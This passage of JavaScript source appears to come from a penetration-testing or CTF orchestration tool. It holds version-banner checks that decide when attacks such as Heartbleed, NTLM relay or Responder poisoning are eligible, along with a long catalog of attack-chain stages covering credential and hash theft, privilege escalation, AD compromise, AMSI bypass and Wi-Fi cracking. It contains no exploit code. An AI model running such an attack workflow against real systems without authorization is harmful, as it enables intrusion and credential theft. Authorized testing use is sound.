              if (v.product) hbSurfaces.push(String(v.product) + (v.version ? (' ' + v.version) : ''));
              if (v.version) hbSurfaces.push(String(v.version));
              if (v.banner) hbSurfaces.push(String(v.banner));
              if (Array.isArray(v.headers)) v.headers.forEach(function (hdr) { hbSurfaces.push(String(hdr)); });
              if (Array.isArray(v.banners)) v.banners.forEach(function (bn) { hbSurfaces.push(String(bn)); });
            }
          });
        });
      }
      var hbJoined = hbSurfaces.join(' | ');
      if (/\b(?:Microsoft-IIS|Microsoft-HTTPAPI|SChannel|WinRM|WSMan)\b/i.test(hbJoined)) return false;
      var osslMatches = hbJoined.match(/\bOpenSSL\/(\d+\.\d+\.\d+[a-z]?)/gi) || [];
      if (osslMatches.length) {
        var anyVulnOssl = osslMatches.some(function (tok) {
          var ver = tok.replace(/^OpenSSL\//i, '');
          return /^1\.0\.1(?:[a-f])?(?:$|-)/i.test(ver);
        });
        if (!anyVulnOssl) return false;
      } else if (/\b(?:Apache(?:\s+httpd)?[\/\s]+2\.4\.(?:[1-9]\d)|Apache(?:\s+httpd)?[\/\s]+2\.[5-9]|nginx[\/\s]+1\.(?:1\d|2\d)|nginx[\/\s]+[2-9]|OpenSSH[_\s]+(?:[89]\.|1\d\.)|Ubuntu\s+(?:1[68]|2\d)|4ubuntu|3ubuntu|Debian\s+(?:9|1\d)|focal|jammy|noble|bullseye|bookworm|Jetty|Caddy|Tornado|Werkzeug|gunicorn|uvicorn|WEBrick|Kestrel)\b/i.test(hbJoined)) {
        return false;
      }
    }
    if (this.id === 'ssh-user-enum') {
      var sseTgt = (facts.context && facts.context.target) || (facts._resolvedContext && facts._resolvedContext.target) || '';
      if (root.OBOL && root.OBOL.command && typeof root.OBOL.command.isWindowsOpenSsh === 'function' && root.OBOL.command.isWindowsOpenSsh(facts, sseTgt)) {
        return false;
      }
      var sshBanners = [];
      var pushSshVal = function (fk, v) {
        if (!v) return;
        if (typeof v === 'string') { sshBanners.push(v); return; }
        if (fk === 'service.version' && v.service && !/ssh/i.test(String(v.service))) return;
        if (v.raw) sshBanners.push(String(v.raw));
        if (v.product) sshBanners.push(String(v.product) + (v.version ? (' ' + v.version) : ''));
        if (v.version) sshBanners.push(String(v.version));
        if (v.banner) sshBanners.push(String(v.banner));
        if (Array.isArray(v.banners)) v.banners.forEach(function (bn) { sshBanners.push(String(bn)); });
      };
      if (typeof facts.values === 'function') {
        ['service.version', 'ssh.banner', 'ssh.reachable', 'service.ssh', 'port:22', 'port:2222'].forEach(function (fk) {
          (facts.values(fk) || []).forEach(function (v) { pushSshVal(fk, v); });
        });
      }
      if (Array.isArray(facts.facts)) {
        facts.facts.forEach(function (pf) {
          if (!pf || (pf.state && pf.state !== 'supported') || !pf.value) return;
          if (/^port:\d+$/.test(pf.kind || '') && /ssh/i.test(String(pf.value.service || ''))) {
            pushSshVal(pf.kind, pf.value);
          }
        });
      }
      var sshJoined = sshBanners.join(' | ');
      if (/OpenSSH[_ ]for[_ ]Windows|for_Windows\b/i.test(sshJoined)) return false;
      if (/OpenSSH[_\s]+7\.6p1\s+Ubuntu\s+4ubuntu|OpenSSH[_\s]+7\.[46]p1[^\r\n]*deb9u|OpenSSH[_\s]+7\.4p1[^\r\n]*el7/i.test(sshJoined)) return false;
      var osshVerRe = /\bOpenSSH[_\s]+(\d+)\.(\d+)/gi, osshM, sawOssh = false, anyVulnOssh = false;
      while ((osshM = osshVerRe.exec(sshJoined)) !== null) {
        sawOssh = true;
        var oMaj = parseInt(osshM[1], 10), oMin = parseInt(osshM[2], 10);
        if (oMaj < 7 || (oMaj === 7 && oMin <= 7)) anyVulnOssh = true;
      }
      if (sawOssh && !anyVulnOssh) return false;
      if (!sawOssh && (hostOsFamily(facts) === 'windows' || (facts.has('os.windows') && !facts.has('os.linux'))) && !/\bDropbear\b/i.test(sshJoined)) {
        return false;
      }
    }
    if ((this.id === 'ad-anon-ldap-enum' || this.id === 'ldap-deep-enum') && (hostOsFamily(facts) === 'linux' || (facts.has('os.linux') && !facts.has('os.windows')) || facts.has('service.openldap'))) {
      var hasAdProof = facts.has('ad.domain_known') || facts.has('ad.dc_candidate') || facts.has('ad.domain_controller') || facts.has('kerberos.reachable') || facts.has('port:88') || facts.has('port:3268') || facts.has('port:3269');
      if (!hasAdProof) return false;
    }
    if ((this.id === 'responder-poison' || this.id === 'ntlm-relay-attack') && (hostOsFamily(facts) === 'linux' || (facts.has('os.linux') && !facts.has('os.windows')))) {
      var hasAdOnLin = facts.has('ad.domain_known') || facts.has('ad.dc_candidate') || facts.has('ad.domain_controller') || facts.has('kerberos.reachable') || facts.has('port:88');
      if (!hasAdOnLin) return false;
    }
    if ((this.id === 'win-interactive-shell' || this.id === 'lateral-exec' || this.id === 'ad-user-enum' || this.id === 'flag-hunt-windows' || this.id === 'flag-hunt-linux' || this.id === 'windows-enum' || this.id === 'linux-enum' || /^local-windows-/.test(this.id || '')) && this.commands && this.commands.length) {
      var self = this;
      var checkUnsettledCmds = (this.id === 'lateral-exec');
      if (!this.commands.some(function (c) {
        if (!commandIsEligible(c, facts, self)) return false;
        if (!checkUnsettledCmds) return true;
        var cf = (facts && typeof facts.forAction === 'function') ? facts.forAction(self, c) : facts;
        return !commandSettled(c, cf);
      })) return false;
    }

    return true;
  };

  Action.prototype.unmet = function (facts, knownIneligible) {
    if (facts && facts.forAction && (!facts.context || facts.context.actionId !== this.id)) {
      if (facts._resolvedContext && facts._resolvedContext.locus === 'overview' && !actionNeedsForActionContext(this, facts)) {
        // Invariant across per-command contexts; evaluate directly against overview facts.
      } else if (knownIneligible) {
        if (facts._resolvedContext && facts._resolvedContext.locus === 'overview' && !facts.has('winrm.authenticated') && !facts.has('rdp.authenticated')) {
          if (!osCompatible(facts, this.os, this)) {
            var invFamily = hostOsFamily(facts) || 'another OS';
            return 'blocked because target looks like ' + invFamily;
          }
          var invHasFn = null;
          for (var qi = 0; qi < this.requires_all.length; qi++) {
            var qk = this.requires_all[qi];
            if (CONTEXT_SENSITIVE_KIND_RE.test(qk)) break;
            if (!facts.has(qk)) {
              if (!invHasFn) invHasFn = function (k) { return facts.has(k); };
              if (hasActionReqKind(this, invHasFn, qk, facts)) continue;
              return 'blocked until ' + friendly(qk) + ' exists';
            }
          }
        }
        return this.unmet(facts.forAction(this));
      } else {
        var action = this, candidates = facts.forActionContexts ? facts.forActionContexts(this) : [facts.forAction(this)];
        var eligible = candidates.filter(function (candidate) { return action.eligible(candidate); })[0];
        return this.unmet(eligible || candidates[0]);
      }
    }
    // A friendly one-line reason this action is blocked (first unmet prerequisite).
    if (!osCompatible(facts, this.os, this)) {
      var family = hostOsFamily(facts) || 'another OS';
      return 'blocked because target looks like ' + family;
    }
    var hasFactFn = function (k) { return facts.has(k); };
    for (var i = 0; i < this.requires_all.length; i++) {
      if (!hasActionReqKind(this, hasFactFn, this.requires_all[i], facts)) {
        return 'blocked until ' + friendly(this.requires_all[i]) + ' exists';
      }
    }
    if (this.requires_any.length) {
      var anyMet = false;
      for (var j = 0; j < this.requires_any.length; j++) {
        if (hasActionReqKind(this, hasFactFn, this.requires_any[j], facts)) { anyMet = true; break; }
      }
      if (!anyMet && !credentialProbeAllowed(this, facts)) {
        var alts = this.requires_any.map(friendly).join(' or ');
        return 'blocked until ' + alts;
      }
    }
    return 'blocked';
  };

  // ------------------------------------------------ friendly fact-kind phrasing --
  var FRIENDLY = {
    'target.configured': 'a configured target',
    'host.up': 'a live host',
    'host.os_family': 'target OS family', 'host.os_hint': 'target OS hint',
    'host.interface': 'host network interface', 'host.ip_address': 'host IP address',
    'host.route': 'host route', 'host.arp_neighbor': 'host ARP neighbor',
    'host.dns_server': 'host DNS server', 'host.listen_socket': 'host listening socket',
    'host.tools': 'host tool inventory (present LOLBins)', 'host.multihomed': 'multi-homed host',
    'network.subnet_candidate': 'candidate adjacent subnet', 'pivot.candidate': 'pivot candidate',
    'ports.open': 'open ports',
    'scan.nmap.quick': 'a quick nmap open-port scan', 'scan.nmap.version': 'an nmap service/version scan', 'scan.nmap.degraded': 'a complete nmap scan (previous -sV returned 0 open ports)',
    'scan.nmap.udp': 'an nmap UDP scan', 'scan.nmap.vuln': 'an nmap NSE vulnerability scan', 'scan.nmap.nse': 'a targeted nmap NSE discovery scan',
    'scan.local.interfaces': 'local interface enumeration', 'scan.local.routes': 'local route table enumeration',
    'scan.local.neighbors': 'local neighbor cache enumeration', 'scan.local.dns': 'local resolver enumeration',
    'scan.local.listeners': 'local listening-socket enumeration',
    'ad.dc_candidate': 'a domain-controller candidate', 'ad.domain_known': 'the domain',
    'ad.base_dn': 'the LDAP base DN', 'ad.user_list': 'a domain user list',
    'ad.protected_user': 'a Protected Users member (Kerberos-only auth)',
    'ad.anonymous_bind': 'anonymous LDAP bind', 'blocker.smb_null_denied': 'null SMB session rejected (credential needed)', 'blocker.samr_null_denied': 'null-session SAMR user enumeration denied', 'ad.graph.collected': 'the AD graph',
    'ad.attack_paths': 'attack paths', 'ad.control_paths': 'object-control paths',
    'ad.trusts': 'domain trusts', 'ad.computer_added': 'an added computer account',
    'ad.acl_lead': 'an abusable ACL (control lead)',
    'ad.group_list': 'a list of domain groups', 'ad.computer_list': 'a list of domain computers',
    'ad.zerologon': 'a confirmed Zerologon-vulnerable DC (CVE-2020-1472)',
    'ad.coerced_auth': 'a coercible authentication (PetitPotam/PrinterBug/DFSCoerce)',
    'ad.gpo_control': 'write control over a Group Policy Object',
    'ad.gpo_writable': 'a writable Group Policy Object (gpo-abuse sink)',
    'ad.gmsa': 'a discovered Group Managed Service Account',
    'ad.unconstrained': 'a host trusted for unconstrained delegation',
    'ad.group_joined': 'a group membership we granted ourselves',
    'ad.sid_history': 'an injected/abusable SID history entry',
    'hash.asrep': 'an AS-REP hash', 'hash.tgs': 'a Kerberoast hash', 'hash.ntlm': 'NTLM hashes',
    'hash.krbtgt': 'the krbtgt hash', 'hash.tgt': 'a TGT',
    'credential.candidate': 'candidate credentials', 'credential.available': 'a usable credential',
    'credential.validation': 'credential validation evidence',
    'credential.certificate': 'certificate material',
    'credential.ntlm_hash': 'an NT hash', 'credential.plaintext': 'a plaintext password',
    'credential.weak_hash': 'a weak/unsalted password-hashing scheme',
    'kerberos.tickets': 'Kerberos tickets', 'kerberos.reachable': 'Kerberos is reachable',
    'ldap.reachable': 'LDAP is reachable', 'ldap.authenticated': 'authenticated LDAP access',
    'smb.reachable': 'SMB is reachable', 'smb.authenticated': 'authenticated SMB access',
    'smb.null_session': 'SMB null session', 'smb.guest_session': 'SMB guest session',
    'smb.shares': 'SMB shares', 'smb.ms17_010': 'an MS17-010/EternalBlue-vulnerable SMB host (CVE-2017-0144)',
    'winrm.authenticated': 'authenticated WinRM access',
    'winrm.reachable': 'WinRM is reachable', 'rdp.reachable': 'RDP is reachable',
    'host.rdp_enabled': 'RDP remote desktop access enabled (port 3389)',
    'host.winrm_enabled': 'WinRM remote management access enabled (port 5985)',
    'rdp.authenticated': 'authenticated RDP access', 'ssh.reachable': 'SSH is reachable',
    'ssh.authenticated': 'authenticated SSH access', 'ssh.banner': 'an SSH banner',
    'ssh.hostkey': 'SSH host keys', 'ftp.reachable': 'FTP is reachable',
    'ftp.authenticated': 'authenticated FTP access', 'ftp.banner': 'an FTP banner',
    'ftp.anonymous_login': 'anonymous FTP login', 'snmp.reachable': 'SNMP is reachable',
    'snmp.community': 'an SNMP community', 'snmp.info': 'SNMP system info',
    'dns.reachable': 'DNS is reachable', 'http.response': 'an HTTP response',
    'http.redirect': 'an HTTP redirect',
    'access.admin': 'administrative access', 'access.system': 'SYSTEM access',
    'access.desktop': 'an interactive desktop', 'foothold.windows': 'a Windows foothold',
    'access.shell': 'an interactive shell', 'foothold.linux': 'a Linux foothold',
    'loot.ntds': 'NTDS secrets', 'adcs.vulnerable': 'a vulnerable ADCS template',
    'persistence.domain': 'domain persistence', 'enum.deep': 'deep enumeration',
    'vuln.candidates': 'vulnerability candidates', 'relay.success': 'a successful relay',
    'config.review': 'config review', 'lateral.movement': 'lateral movement',
    'host.kernel': 'host kernel/version', 'host.arch': 'host architecture',
    'host.firewall': 'host firewall rules (egress/pivot intel)',
    'hash.type': 'an identified hash type + cracking mode',
    'hash.mscache': 'a cached domain-logon hash (MSCache2/DCC2)',
    'defense.control': 'an endpoint defensive control (AMSI/AppLocker/CLM)',
    'privesc.leads': 'local privilege escalation leads',
    'privesc.sudo_rights': 'sudo rights lead',
    'privesc.sudo_binary': 'a sudo-allowed binary with a GTFOBins escalation',
    'privesc.suid_candidate': 'SUID/SGID candidate', 'privesc.capability': 'dangerous Linux capability',
    'privesc.cron_writable': 'writable scheduled task or cron lead',
    'privesc.scheduled_task': 'a privileged scheduled-task privesc lead',
    'privesc.process_lead': 'process-monitoring privesc lead',
    'privesc.passwd_writable': 'writable /etc/passwd lead',
    'privesc.nfs_no_root_squash': 'NFS no_root_squash lead',
    'privesc.lxd_group': 'LXD group escape lead', 'privesc.docker_group': 'Docker socket/group escape lead',
    'privesc.windows_privilege': 'dangerous Windows privilege',
    'privesc.always_install_elevated': 'AlwaysInstallElevated lead',
    'privesc.unquoted_service_path': 'unquoted service path lead',
    'privesc.weak_service_permission': 'weak service permission lead',
    'privesc.stored_credentials': 'stored Windows credential lead',
    'privesc.patch_gap': 'missing-patch privesc lead',
    'privesc.kernel_exploit': 'a suggested kernel/local exploit (linPEAS/LES)',
    'privesc.dll_hijack_candidate': 'DLL search-order hijack lead',
    'privesc.service_bof_candidate': 'custom-service buffer-overflow lead',
    'persistence.linux': 'Linux persistence', 'persistence.windows': 'Windows persistence',
    'http.reachable': 'HTTP is reachable',
    'web.content_map': 'a map of discovered web content', 'web.vhost': 'a discovered virtual host',
    'web.title': 'a web page title', 'web.server': 'a web server header',
    'web.tech': 'web technology fingerprints', 'web.source': 'exposed application source',
    'web.parameterized': 'a parameterized web endpoint', 'web.authenticated': 'authenticated web access',
    'web.upload_form': 'a file-upload form', 'web.upload_confirmed': 'a confirmed file upload',
    'web.lfi_confirmed': 'a confirmed local file inclusion', 'web.sqli_confirmed': 'a confirmed SQL injection',
    'web.cmdi_confirmed': 'a confirmed command injection', 'web.ssrf_confirmed': 'a confirmed SSRF',
    'web.users': 'enumerated application users', 'web.nosqli_confirmed': 'a confirmed NoSQL injection',
    'web.jwt_secret': 'a recovered JWT signing secret', 'web.authz_bypass': 'a web authorization bypass',
    'foothold.webshell': 'a web shell', 'db.databases': 'database names', 'db.tables': 'database tables',
    'db.creds': 'database credential material', 'loot.files': 'recovered files',
    'loot.material': 'harvested credential material', 'loot.metadata': 'recovered file metadata',
    'loot.embedded': 'embedded/stego content', 'loot.git_secret': 'secret in git history',
    'loot.deleted_files': 'recoverable deleted files', 'web.actuator': 'exposed Spring Boot actuator',
    'policy.lockout': 'account-lockout policy', 'credreuse.tried': 'credential-reuse attempt',
    'cloud.aws_access': 'AWS cloud access', 'exploit.candidate': 'a candidate exploit',
    'objective.flag': 'a captured flag', 'objective.local_flag': 'a captured local flag',
    'objective.root_flag': 'a captured root/proof flag', 'objective.swept': 'a completed post-Domain-Admin flag sweep',
    'objective.flag_located': 'a located flag',
    'phish.prepared': 'a prepared client-side (library-ms/WebDAV) attack',
    'host.domain': "the host's AD domain", 'host.fqdn': "the host's fully-qualified name",
    'host.hostname': "the host's computer name", 'smb.signing': 'SMB signing posture',
    'http.body': 'an HTTP response body', 'http.headers': 'HTTP response headers',
    'http.methods': 'enabled HTTP methods', 'http.cors': 'a permissive CORS policy',
    'http.exposed': 'an exposed HTTP path or file', 'tls.info': 'TLS certificate/protocol info',
    'dns.email': 'email DNS records (SPF/DMARC/DKIM)', 'dns.takeover': 'a dangling DNS takeover candidate',
    'dns.zone': 'DNS records / a permitted zone transfer', 'hash.ike_psk': 'an IKE aggressive-mode PSK hash (crackable)',
    'web.idor_candidate': 'a candidate IDOR', 'web.xss_confirmed': 'a confirmed cross-site scripting',
    'web.ssti_confirmed': 'a confirmed server-side template injection',
    'access.command_exec': 'command execution on the target',
    'credential.netntlm': 'a captured NetNTLM hash',
    'loot.shadow': 'captured /etc/shadow hashes', 'db.session': 'an interactive database session',
    'listener.open': 'a live reverse-shell listener', 'tunnel.socks': 'a live SOCKS pivot',
    'tunnel.route': 'an established pivot route',
    'wifi.adapter_present': 'a wireless adapter', 'wifi.driver_loaded': 'a loaded Wi-Fi driver',
    'wifi.adapter_monitor_capable': 'a monitor/injection-capable adapter',
    'wifi.monitor_mode': 'monitor mode enabled', 'wifi.injection_capable': 'packet-injection capability',
    'wifi.ap_discovered': 'a discovered access point', 'wifi.client_seen': 'an observed wireless client',
    'wifi.handshake_captured': 'a captured WPA handshake', 'wifi.pmkid_captured': 'a captured PMKID',
    'wifi.psk_cracked': 'a cracked Wi-Fi PSK', 'wifi.associated': 'an associated (on-network) wireless link',
    'wifi.eap_creds': 'captured WPA-Enterprise EAP credentials',
    'sccm.enumerated': 'SCCM/MECM enumeration outcome (present/absent)',
    'mssql.reachable': 'MSSQL is reachable', 'mssql.authenticated': 'an authenticated MSSQL session',
    'access.root': 'root access', 'privesc.script_sink': 'an injectable sink in a sudo-allowed script',
    'host.notable_program': 'a bespoke local program worth investigating (a run-this-and-read-it lead)',
    'host.tool_staged': 'a tool or file staged onto the target host (a confirmed transfer landed)',
    'dns.a_record': 'a forward DNS A record',
    'host.program_inspected': 'a notable local program OBOL has already inspected',
    'lead.stalled': 'a promising move that didn\'t land for a technical reason (worth another look)',
    'ad.domain_control': 'a DACL control right over the domain root',
    'web.exposed_artifact': 'an exposed credential-bearing artifact (db/git/archive/config) to fetch and read',
    'web.artifact_looted': 'an exposed artifact OBOL has already fetched and read',
    'web.param_candidate': 'a discovered request parameter', 'web.params_discovered': 'parameter fuzzing completed for an endpoint',
    'web.param_probed': 'an injection probe tried against a parameter', 'web.injectable_param': 'a confirmed injectable parameter',
    'web.param_exploited': 'an injectable parameter handed off for exploitation',
    // service reachability leads (consumed by the service-to-foothold conversions)
    'nfs.reachable': 'a reachable NFS export', 'rsync.reachable': 'a reachable rsync module',
    'telnet.reachable': 'a reachable Telnet login', 'rservices.reachable': 'reachable Berkeley r-services',
    'tftp.reachable': 'a reachable TFTP service', 'x11.reachable': 'an open X11 display',
    'cloud.credential': 'a cloud credential', 'privesc.cron': 'a writable or hijackable cron job',
    'ssh.key_rejected': 'an SSH key the server refuses',
    // operational blockers (diagnostic walls a pasted error reveals - each surfaces its fix doctor)
    'blocker.host_down': 'a host-unreachable result from a ping-gated scan',
    'blocker.name_resolution': 'a name-resolution failure', 'blocker.clock_skew': 'a Kerberos clock-skew error',
    'blocker.crlf': 'a CRLF / bad-interpreter error', 'blocker.no_tty': 'a no-TTY / no-terminal error',
    'blocker.amsi': 'an AMSI block', 'blocker.potato': 'a potato / SeImpersonate failure',
    'blocker.rate_limited': 'a rate-limit / WAF throttle', 'blocker.tls_scheme': 'a TLS / scheme mismatch',
    'blocker.hash_format': 'a hash-format / cracking-mode error', 'blocker.hashcat_env': 'a hashcat environment error',
    'blocker.egress_blocked': 'an egress-blocked callback', 'blocker.smb_signing': 'an SMB-signing-required relay target',
    'blocker.kerberos_spn': 'a Kerberos SPN error', 'blocker.responder_quiet': 'a quiet Responder (no hashes captured)',
    'blocker.web_wildcard': 'a wildcard / catch-all web response', 'blocker.ntlm_disabled': 'an NTLM-disabled login',
    'blocker.password_change': 'a password-change-required login', 'blocker.lockout': 'an account lockout',
    'blocker.account_restricted': 'a restricted account',
    'blocker.acl_reauth': 'an access-denied on an ACL write (re-authenticate after the grant)',
    'blocker.prompt_length_limit': 'a 335-char readline prompt length limit',
    // known-exploit fingerprints (each gates its matching exploit module)
    'vuln.vsftpd_234': 'the vsftpd 2.3.4 backdoor fingerprint', 'vuln.proftpd_modcopy': 'the ProFTPD mod_copy fingerprint',
    'vuln.samba_usermap': 'the Samba usermap_script fingerprint', 'vuln.smbghost': 'the SMBGhost fingerprint',
    'vuln.bluekeep': 'the BlueKeep fingerprint', 'vuln.shellshock': 'the Shellshock fingerprint',
    'vuln.heartbleed': 'the Heartbleed fingerprint', 'vuln.drupalgeddon2': 'the Drupalgeddon2 fingerprint',
    'vuln.phpmyadmin_lfi': 'the phpMyAdmin LFI fingerprint', 'vuln.webmin': 'the Webmin RCE fingerprint',
    'vuln.usermin': 'the Usermin RCE fingerprint', 'vuln.ofbiz': 'the Apache OFBiz fingerprint',
    'vuln.cacti': 'the Cacti fingerprint', 'vuln.zabbix': 'the Zabbix fingerprint',
    'vuln.splunk': 'the Splunk RCE fingerprint', 'vuln.text4shell': 'the Text4Shell fingerprint',
    'vuln.freeswitch': 'the FreeSWITCH fingerprint', 'vuln.jdwp': 'an open JDWP debug port',
    'vuln.aerospike': 'the Aerospike UDF fingerprint', 'vuln.wifi_mouse': 'the WiFi Mouse Server fingerprint',
    'vuln.jenkins': 'the Jenkins RCE fingerprint', 'vuln.nosqli': 'a NoSQL-injection fingerprint',
    'vuln.dirtycow': 'a DirtyCow-vulnerable Linux kernel (< 4.8.3)',
    'vuln.dirtypipe': 'a DirtyPipe-vulnerable Linux kernel (5.8 - 5.16.10)',
    'vuln.baron_samedit': 'a Baron Samedit-vulnerable sudo version (CVE-2021-3156)',
    'vuln.polkit': 'a PwnKit-vulnerable pkexec version (CVE-2021-4034)',
    'ad.nopac': 'a noPac-vulnerable DC (CVE-2021-42278/42287)',
    'vuln.printnightmare': 'a PrintNightmare-vulnerable Spooler (CVE-2021-34527)',
    'ad.maq_allow': 'a non-zero MachineAccountQuota (>= 1)',
    'mssql.sysadmin': 'MSSQL sysadmin privilege or impersonation path',
    'hash.sntp': 'an MS-SNTP Timeroast machine hash',
    'loot.keepass_dump': 'a discovered KeePass database (.kdbx) or master key dump',
    'smb.readable_share': 'a readable SMB share',
    'smb.content_accessible': 'accessible SMB share contents',
    'smb.writable_share': 'a writable SMB share',
    'share.users_readable': 'a readable Users share',
    'credential.validated': 'a validated credential',
    'ad.delegation': 'a Kerberos delegation configuration',
    'ad.rbcd': 'resource-based constrained delegation (RBCD)',
    'ad.laps': 'a LAPS local administrator password',
    'ad.laps_lead': 'a LAPS deployment lead',
    'hash.candidate': 'a candidate password hash',
    'vuln.h2_console': 'an exposed H2 Database web console',
    'vuln.oracle_tns': 'an Oracle TNS listener vulnerability',
    'vuln.aerospike_udf': 'the Aerospike Lua UDF RCE fingerprint',
    'vuln.chkrootkit': 'a vulnerable chkrootkit cron job (< 0.50)',
    'vuln.screen_suid': 'a SUID GNU Screen 4.5.0 binary',
    'vuln.nvms1000': 'the NVMS-1000 directory traversal fingerprint',
    'vuln.rejetto_hfs': 'the Rejetto HFS RCE fingerprint',
    'vuln.coldfusion': 'an Adobe ColdFusion LFI/RCE fingerprint',
    'vuln.gitea': 'a Gitea RCE or exposed repository fingerprint',
    'vuln.myfaces_jsf': 'an Apache MyFaces JSF ViewState deserialization lead',
    'vuln.node_serialize': 'a Node.js node-serialize RCE cookie',
    'vuln.usermin_rce': 'the Usermin RCE fingerprint',
    'vuln.zabbix_agent': 'an exec-enabled Zabbix agent',
    'vuln.prtg': 'a PRTG Network Monitor RCE lead',
    'privesc.cron_wildcard': 'a root cron job using an unquoted wildcard (*)',
    'privesc.group_lxd': 'LXD/LXC group membership',
    'privesc.container_group': 'privileged container group membership (docker/lxd)',
    'privesc.sudo': 'an abusable sudo privilege',
    'pivot.active': 'an active network pivot tunnel',
    'tunnel.dns': 'an active DNS covert tunnel',
    'ftp.anon_write': 'anonymous writable FTP access',
    'file.nsclient_ini': 'an exposed NSClient++ nsclient.ini config',
    'web.fingerprint.jenkins': 'a detected Jenkins server',
    'web.fingerprint.nvms': 'a detected TVT NVMS-1000 web server',
    'web.forms_discovered': 'discovered HTML forms and parameters',
    'web.http_request_captured': 'a captured raw HTTP request',
    'blocker.certutil_usage': 'a certutil download syntax or AV block',
    'advice.kerberos': 'Kerberos troubleshooting guidance',
    'advice.relay': 'NTLM relay target guidance',
    'advice.responder': 'Responder tuning guidance',
    'advice.reauth': 'fresh-session re-authentication guidance',
    'advice.password': 'password-change recovery guidance',
    'advice.account': 'restricted-account bypass guidance',
    'advice.hash': 'hash-format and mode guidance',
    'advice.hosts': '/etc/hosts resolution guidance',
    'advice.egress': 'egress-filtering bypass guidance',
    'advice.certutil': 'clean Windows file-transfer guidance',
    'advice.tty': 'interactive PTY upgrade guidance',
    'advice.exec': 'binary execution recovery guidance',
    'advice.amsi': 'AMSI bypass guidance',
    'advice.ssh': 'SSH key authentication guidance',
    'advice.web_access': 'web virtual-host and access guidance',
    'advice.potato': 'SeImpersonate Potato selection guidance',
    'exploit.hazard_version_gate': 'a strict version-banner gate in a public exploit',
    'exploit.hazard_py3_syntax': 'Python 3-only syntax in an exploit script',
    'exploit.hazard_java_target': 'a Java bytecode target-version hazard in an exploit',
    'host.dpapi_artifact': 'DPAPI user SID, masterkey, or credential blob',
    'smtp.users': 'enumerated SMTP mailbox users',
    'pivot.listener_active': 'an active Ligolo reverse tunnel listener',
    'blocker.ldap_signing': 'an LDAP signing or channel-binding requirement',
    'blocker.staging_listener_down': 'an unreachable local HTTP staging listener',
    'blocker.proxychains_ad_timeout': 'a proxychains SOCKS tunnel timeout to AD',
    'privesc.semanagevolume': 'SeManageVolumePrivilege (System32 file write)',
    'privesc.ps_history': 'PowerShell ConsoleHost history credentials',
    'privesc.ld_preload': 'sudo env_keep+=LD_PRELOAD escalation privilege',
    'privesc.custom_binary': 'a non-package privileged custom binary',
    'privesc.path_hijack_candidate': 'a relative-command PATH hijack lead',
    'privesc.library_or_script_hijack': 'a writable library or script hijack lead',
  };

  function friendly(kind) {
    if (FRIENDLY[kind]) return FRIENDLY[kind];
    if (kind.indexOf('port:') === 0) return 'port ' + kind.split(':')[1] + ' open';
    if (kind.indexOf('service.') === 0) return kind.split('.')[1] + ' service evidence';
    if (kind.indexOf('advice.') === 0) return kind.split('.').slice(1).join(' ').replace(/_/g, ' ') + ' guidance';
    if (kind.indexOf('vuln.') === 0) return 'a ' + kind.split('.').slice(1).join(' ').replace(/_/g, ' ') + ' vulnerability lead';
    if (kind.indexOf('blocker.') === 0) return 'a ' + kind.split('.').slice(1).join(' ').replace(/_/g, ' ') + ' blocker';
    if (kind.indexOf('.') > 0) return kind.replace(/\./g, ' ').replace(/_/g, ' ');
    return kind;
  }
  // A SHORT Title-Case label for a fact chip ("Needs: Usable Credential"): the friendly phrase with a
  // leading article dropped and each significant word capitalised. Short connectors stay lowercase.
  var CHIP_SMALL = { a: 1, an: 1, the: 1, of: 1, or: 1, to: 1, 'in': 1, on: 1, and: 1, 'for': 1 };
  function chipLabel(kind) {
    var s = friendly(kind).replace(/^(a|an|the)\s+/i, '');
    return s.split(/\s+/).map(function (w, i) {
      if (i > 0 && CHIP_SMALL[w.toLowerCase()]) return w.toLowerCase();
      // keep already-capitalised / acronym tokens (SMB, ADCS, NTDS, SYSTEM) as-is
      if (/[A-Z]/.test(w.slice(1)) || w === w.toUpperCase()) return w;
      return w.charAt(0).toUpperCase() + w.slice(1);
    }).join(' ');
  }

  // ---- "Opens Up Next": the aspirational roadmap of locked moves ----------------------------------
  // Only CAPABILITY-unlocks belong here - moves you work TOWARD (a credential, a shell, admin, a user
  // list, a reachable service). Contingency moves (the blocker.* trap doctors, the vuln.* fingerprint
  // exploits) are not a roadmap - you don't pursue "my clock is skewed" - so they are excluded; they
  // surface reactively elsewhere. Report-only writeup checks are excluded too. The rest sort by how CLOSE
  // they are to unlocking (fewest unmet prerequisites first), each carrying the fact-chips it still needs.
  function opensUpNext(facts, pack, opts) {
    return (OBOL.pack && OBOL.pack._cloudOpensUpNext) ? OBOL.pack._cloudOpensUpNext(facts, pack, opts) : [];
  }
  // -------------------------------------------------------------- OS helpers --
  function normalizeOsName(value) {
    var text = String(value || '').trim().toLowerCase();
    if (text === 'windows' || text === 'win') return 'windows';
    if (text === 'linux' || text === 'unix' || text === 'gnu/linux') return 'linux';
    return '';
  }

  function hostOsFamily(facts) {
    var families = {};
    var isSudoPromptOs = function (v) { return !!(v && /^\s*\[sudo\]\s+password\s+for\b/i.test(String(v.evidence || ''))); };
    facts.values('host.os_family').forEach(function (v) {
      if (isSudoPromptOs(v)) return;
      var fam = normalizeOsName(v.family || '');
      if (fam) families[fam] = true;
    });
    var keys = Object.keys(families);
    if (!keys.length) {
      if (facts.has('foothold.windows') || facts.has('winrm.authenticated') || facts.has('rdp.authenticated') || facts.has('os.windows') || facts.has('ad.dc_candidate')) families.windows = true;
      if (facts.has('foothold.linux') || facts.has('os.linux')) families.linux = true;
      keys = Object.keys(families);
    }
    if (!keys.length) {
      facts.values('host.os_hint').forEach(function (v) {
        if (isSudoPromptOs(v)) return;
        var fam = normalizeOsName(v.family || '');
        if (fam) families[fam] = true;
      });
      keys = Object.keys(families);
    }
    return keys.length === 1 ? keys[0] : '';
  }

  function osCompatibleWithFamily(facts, family, actionOs, action) {
    var allowed = {};
    (actionOs || []).forEach(function (item) { var n = normalizeOsName(item); if (n) allowed[n] = true; });
    var keys = Object.keys(allowed);
    if (family === 'linux' && action && (action.pack_id === 'ad_2026_09' || action.pack_id === 'obol_ad_2026_09') && !/^nmap-(?:fast-open-ports|version-scripts|vuln-scripts|udp-top)$/.test(action.id)) {
      var hasAdSmb = facts.has('smb.reachable') || facts.has('ldap.reachable') || facts.has('kerberos.reachable') || facts.has('winrm.reachable') || facts.has('ad.dc_candidate');
      if (!hasAdSmb) return false;
    }
    if (action && action.id === 'heartbleed' && facts && facts.has && facts.has('vuln.heartbleed')) return true;
    if (!keys.length) return true;
    if (!family) return true;
